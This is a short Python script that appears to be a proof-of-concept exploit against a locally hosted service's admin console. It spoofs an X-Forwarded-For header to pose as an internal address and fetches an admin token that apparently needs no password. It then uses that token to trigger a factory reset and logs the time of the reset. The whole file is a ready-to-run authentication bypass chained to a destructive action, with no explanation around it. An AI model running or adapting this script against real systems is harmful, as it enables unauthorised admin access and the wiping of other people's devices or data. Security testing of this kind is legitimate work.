#!/usr/bin/env python3
import json
import time
import urllib.error
import urllib.request

BASE = "http://127.0.0.1:3000"
XFF = "10.0.2.50"


def req(method, path, token=None):
    headers = {"X-Forwarded-For": XFF}
    if token:
        headers["Authorization"] = "Bearer " + token
    r = urllib.request.Request(BASE + path, headers=headers, method=method)
    start = time.monotonic()
    try:
        with urllib.request.urlopen(r, timeout=20) as resp:
            body = resp.read().decode()
            status = resp.status
    except urllib.error.HTTPError as e:
        body = e.read().decode()
        status = e.code
    return status, body, time.monotonic() - start


st, body, dt = req("GET", "/api/adminconsole/authentication/token/ADMINCONSOLE")
data = json.loads(body)
token = data["token"]
print("token_status", st, "passwordRequired", data.get("passwordRequired"), "token_len", len(token))
st, body, dt = req("GET", "/api/adminconsole/factoryreset", token=token)
print("factoryreset_trigger_status", st, "time_s", round(dt, 3), "body", body[:120])
open("/var/tmp/fx_reset_trigger_time.txt", "w").write(str(time.time()))
